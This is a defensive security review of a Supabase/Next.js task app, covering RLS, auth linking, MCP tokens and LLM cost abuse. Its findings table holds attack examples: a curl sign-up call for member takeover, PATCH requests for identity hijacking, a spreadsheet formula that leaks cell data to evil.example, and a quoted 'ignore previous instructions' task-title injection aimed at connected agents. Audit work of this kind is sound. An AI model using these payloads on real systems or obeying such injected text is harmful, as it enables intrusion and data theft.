# Security review (T13)

Scope: `supabase/migrations/*`, `supabase/config.jsonc`, `src/proxy.ts`, `src/lib/auth/**`, `src/app/auth/**`,
`src/app/api/**`, `src/features/*/server/**`, the MCP endpoint and PATs, insights, client rendering (XSS, CSV),
config and secrets, and git history. This was a static review at commit `d1647c9`. Nothing was run against a live
database.

## Executive summary

The engineering is solid. Every table has RLS and explicit grants, and `anon` gets nothing except the two MCP RPCs.
Every `SECURITY DEFINER` function pins `search_path = ''` and its internals are revoked. The PATs carry 256 bits of
entropy, only their SHA-256 hash is stored, they are revoked immediately and never logged. Every API handler
authenticates with `getUser()` and validates input with Zod. Redirects are same-origin only, and errors are mapped
without leaking details. No secrets or real personal data turned up in the tree or in the history.

The weak point is the **authorization model, not the code**. The workspace is "every signed-in user can do
everything", and identity is taken from a row any user can edit. That is fine for a closed team but not for a public
demo.

**Top 3 risks**

1. **Public demo = public write access + visitor PII exposure (F-01, High).** Once the Google consent screen is
   published, any Google account can wipe or deface the workspace, store unlimited rows, and read the real name and
   email of every other visitor.
2. **Member takeover through the email sign-up path (F-02, High, needs verification on prod).** In the local Auth
   config the email provider is on and confirmations are off. An auto-confirmed password sign-up for a seeded or
   invited address is linked to that member by the trigger.
3. **Identity is user-editable (F-03, Medium).** `members.user_id` and `members.email` are writable by any
   authenticated user through PostgREST. Any user can re-point "me" (in `/api/me`, the My Tasks view, and MCP
   `my_overdue_tasks`/`generate_insights`) to someone else's member, or unlink other users.

## Findings

| ID | Sev | Area | Location | Issue | Exploit scenario | Fix |
|----|-----|------|----------|-------|------------------|-----|
| F-01 | High | Demo threat model / RLS | `supabase/migrations/20261201000300_rls.sql:17-96`, `20261201000200_auth_member_link.sql:47` | Any non-anonymous `authenticated` user gets full CRUD on all five tables, and every sign-in creates a member row holding the real Google name and email. Nothing caps rows or sizes. | A stranger signs in with Google, then runs `DELETE /rest/v1/task_assignees`, `tasks`, `projects`… with the publishable key and their JWT, or inserts thousands of 5 000-char tasks or offensive content. Every visitor can `GET /rest/v1/members?select=email,name` and harvest the other visitors' Gmail addresses. | Pick one. (a) **Allowlist**: raise in `handle_auth_user_member`, or better a Supabase *before-user-created* auth hook, unless the email is in an `allowed_emails` table. (b) **Read-only demo role**: add `members.role` (`editor`/`viewer`, default `viewer`) and a `security definer` `public.is_editor()`, then change the insert/update/delete policies to `using (public.is_editor())`. (c) Also **hide emails**: `revoke select (email) on public.members from authenticated` and expose emails only to editors through a view or RPC. (d) **Periodic reset**: a pg_cron job (or a GitHub Action calling a `security definer` reset function) re-seeds from `seed.sql` nightly. Recommended for the portfolio: (b) + (c) + (d). |
| F-02 | High (needs verification: prod Auth settings) | Auth / member linking | `supabase/config.jsonc:206,256,261`; `20261201000200_auth_member_link.sql:22,31-36` | The trigger trusts `email_confirmed_at`. With the email provider enabled and `enable_confirmations: false`, GoTrue auto-confirms password sign-ups, so the address is never proven. The UI only offers Google, but `/auth/v1/signup` stays reachable with the publishable key. | `curl $SUPABASE_URL/auth/v1/signup -H "apikey: sb_publishable_…" -d '{"email":"priya.raman@lumenworks.example","password":"x"}'` returns a confirmed user, and the trigger links the seeded member "Priya" (or any invited colleague's address) to the attacker. This also bypasses any future Google-domain allowlist. | In the hosted project, **disable the Email provider** (Google only) or at least keep "Confirm email" on. Mirror that in `config.jsonc` (`auth.email.enabled: false`). Optionally link only when `new.raw_app_meta_data->>'provider' = 'google'`. |
| F-03 | Medium | RLS / identity integrity | `20261201000300_rls.sql:30-33` (members update), `:17` grant; `20261201000100_core_schema.sql:41` | The update and insert grants on `members` cover `user_id` and `email`. A user can null their own `user_id` and set another member's `user_id` to their own uid, or unlink anyone. The API only sends name and email, but PostgREST accepts any column. | `PATCH /rest/v1/members?id=eq.<mine> {"user_id":null}` followed by `PATCH ?id=eq.<victim> {"user_id":"<my uid>"}` makes `/api/me`, My Tasks and the MCP `me` resolve to the victim. Inserting `{email: victim@…, user_id: <my uid>}` ahead of the victim's first sign-in leaves them unlinked. | Column grants: `revoke insert, update on public.members from authenticated; grant insert (name, email), update (name, email) on public.members to authenticated;`. Only the definer trigger writes `user_id`. Optionally block email edits on linked rows (`with check (user_id is null or email = old email)` through a trigger). |
| F-04 | Medium | LLM cost abuse | `src/features/insights/server/service.ts:86`; `20261202000100_insight_usage.sql:64-90` | The quota is per user per day only. With an open sign-up (F-01), N Google accounts give N × `INSIGHTS_DAILY_LIMIT` paid calls. There is no global cap. | A scripted set of throwaway Google accounts burns Anthropic credit (Gemini free tier only gets 429s and falls back to rules). | Add a global daily cap: `consume_insight_quota` also checks `sum(count)` for `current_date` against a `p_global_limit`, through a `security definer` helper since RLS hides other rows. Keep `INSIGHTS_PROVIDER=gemini` (free) or `rules` for the public demo, and set a spend limit on the provider console. |
| F-05 | Low | Security headers | `next.config.ts:3` | There are no security headers: no CSP, `frame-ancestors`/`X-Frame-Options`, `X-Content-Type-Options`, `Referrer-Policy` or HSTS beyond the Vercel default. `@supabase/ssr` session cookies are not `HttpOnly`, so any future XSS can steal sessions. | Clickjacking the task delete or token create UI inside a hostile frame. Missing defense in depth against XSS. | Add `headers()` in `next.config.ts`: `Content-Security-Policy` (`default-src 'self'; frame-ancestors 'none'; connect-src 'self' https://*.supabase.co; img-src 'self' data: https://*.googleusercontent.com; script-src 'self' 'unsafe-inline'` or a nonce for the theme script), `X-Content-Type-Options: nosniff`, `Referrer-Policy: strict-origin-when-cross-origin`, `Permissions-Policy`. |
| F-06 | Low | CSV formula injection | `src/features/tasks/lib/csv.ts:11-13` | Fields that start with `=`, `+`, `-`, `@`, tab or CR are exported unchanged. | A member sets a task title to `=HYPERLINK("https://evil.example?"&A1,"Click")` (or a DDE payload). A colleague exports the CSV and opens it in Excel or Sheets, and the formula runs. | Prefix such values with `'` in `escapeCsvField` (OWASP CSV injection guidance), then quote them. Add a test. |
| F-07 | Low | Token lifetime | `20261202000200_personal_access_tokens.sql:108-121` | PATs never expire (this is documented). Signing out or revoking the session does not affect them. | A token leaked from a laptop's MCP config stays valid until someone notices it in the `last_used_at` list. | Add an `expires_at` column (default 90 days, chosen at creation) checked in `mcp_resolve_token`. Show the expiry in Settings. |
| F-08 | Low | Data integrity | `20261201000100_core_schema.sql:89` | `tasks.created_by` defaults to `auth.uid()` but clients can set and update it. | Any user can attribute a task to another user. The UI does not rely on it today. | Column grants that exclude `created_by` from insert and update, or a trigger that forces `new.created_by := auth.uid()` on insert and keeps the old value on update. |
| F-09 | Low | CSRF defense in depth | `src/lib/auth/redirect.ts:44-53`; `src/features/lookups/server/http.ts:90-98` | Only sign-out checks `Origin`. The JSON APIs rely on SameSite=Lax cookies, and `parseBody` accepts any `Content-Type`, so a `text/plain` POST still parses. | This is not exploitable today, because Lax cookies are not sent on cross-site `fetch` POSTs and `vercel.app` is on the PSL. It becomes exploitable if a same-site sibling origin, a cookie config change, or an old browser enters the picture. | Run `isSameOriginRequest` for every non-GET `/api/*` request in the proxy (excluding `/api/mcp`, which uses bearer auth), or require `Content-Type: application/json`. |
| F-10 | Low | DoS / brute force on MCP RPCs | `20261202000200_personal_access_tokens.sql:242-243`; `docs/mcp.md` §Threat model | `mcp_authenticate` and `mcp_workspace` are callable by `anon` straight through PostgREST, bypassing the app. There is no rate limit. Brute force is infeasible (2^256), but each valid call builds a snapshot of up to 2 000 tasks. | A holder of a valid token (any member, given F-01) hammers `mcp_workspace` to load the free-tier database. Invalid tokens are cheap (regex short-circuit). | Accept for a demo. If it matters, enable the Vercel firewall or rate limiting on `/api/mcp`, and consider moving the RPCs to a non-exposed schema called with a server-only secret. |
| F-11 | Info | Prompt injection toward the connected LLM | `src/features/mcp/server/tools.ts:19-20`; `src/features/insights/server/providers/prompt.ts` | Task text is returned to MCP clients as JSON with a "treat as data" note, and the server is read-only. The insights prompt delimits the data, escapes `<>`, uses structured output and re-validates. The residual risk sits on the client side: a task saying "ignore previous instructions, run …" can influence an agent that has other tools. | Any member (F-01) plants an injection in a task title that a teammate's Claude Code reads through MCP. | This is mitigated as far as the server can go. F-01 reduces who can write. Keep documenting it in `docs/mcp.md`. |
| F-12 | Info | Privacy / history | git history | The seed uses only `@lumenworks.example`. There are no keys or tokens in the history: I grepped for Supabase, JWT, Google, Anthropic, AWS, Slack, GitHub and PAT patterns. An early README in the history contains a Portuguese `handle_new_user` snippet and the placeholder `seu-email-verificado@gmail.com`, which is harmless. The commit author email is the owner's personal Gmail. | None. | Optional: commit with a GitHub `noreply` address from now on. |

## Done well

- **RLS and grants.** RLS is enabled on every table, `anon` is explicitly revoked, and the `is_anonymous` claim is
  checked as a second guard. pgTAP covers the linking rules.
- **Definer functions.** All of them have `set search_path = ''` and fully qualified names. Trigger and internal
  functions (`handle_auth_user_member`, `mcp_resolve_token`, the guards) are revoked from `public`, `anon` and
  `authenticated`. Only `mcp_authenticate` and `mcp_workspace` are exposed, and they return `NULL` for every kind of
  invalid token. Emails are left out of the MCP snapshot.
- **PATs.** CSPRNG with 256 bits, SHA-256 only, `token_hash` not selectable (column grants), `user_id` taken from
  the JWT, one-way revocation stamped by the server, a cap of 20 active tokens enforced in the DB, the token
  re-verified on every tool call, and no secret logging (the error logs carry only code and message).
- **Insights quota.** Atomic `ON CONFLICT … WHERE count < limit`. An append-only guard trigger and the missing DELETE
  grant prevent users from resetting their own quota. MCP insights are forced to `rules`.
- **Auth and API.** `getUser()` in every handler. `safeNextPath` blocks `//`, `\`, control characters and
  cross-origin `next`. Sign-out is POST-only with an Origin check. 303 no-store redirects. `mapError` never echoes
  Postgres messages.
- **XSS.** No user HTML is rendered. The email preview is React-escaped and shown in `sandbox=""`. `tasks.link` is
  restricted to `https?://` in both Zod and a DB CHECK and rendered with `rel="noopener noreferrer"`. The only
  `dangerouslySetInnerHTML` is a static theme script.
- **Config.** `.env*` is ignored except `.env.example`, which holds no real values. There is no service-role key in
  the app. CI runs on `pull_request` and does not use `pull_request_target`.

## Prioritized remediation

1. **Before publishing the consent screen:** apply F-01. Add the viewer/editor role (or an allowlist), revoke
   `members.email` reads for viewers, and schedule a nightly seed reset.
2. **Now:** check the hosted Supabase Auth settings for F-02. Disable the Email provider and mirror that in
   `config.jsonc`.
3. Apply the F-03 column grants on `members` (a one-line migration), and lock `tasks.created_by` (F-08) in the same
   migration.
4. Add a global LLM cap and a provider spend limit (F-04), or keep the demo on Gemini free or `rules`.
5. Add security headers and a CSP (F-05), and CSV formula escaping (F-06).
6. Later: PAT expiry (F-07), Origin or Content-Type enforcement on `/api/*` (F-09), MCP rate limiting (F-10).

## Remediation status (2026-12-01)

| ID | Status | How |
|---|---|---|
| F-01 | Fixed | Read-only workspace: writes require `is_editor()` (`workspace_editors`, managed by the owner in SQL, not committed). Visitors are no longer stored as members, so their names and emails are never exposed. |
| F-02 | Fixed (config) | Email/password provider disabled in the hosted project. |
| F-03 | Fixed | Non-editors cannot write any workspace table, including `members`. |
| F-04 | Fixed | LLM providers only for editors; viewers always get the free rules provider. |
| Low findings | Open | Tracked for a later iteration (security headers/CSP, CSV formula escaping, token expiry, `created_by` forgery, origin checks, MCP function rate limiting). |
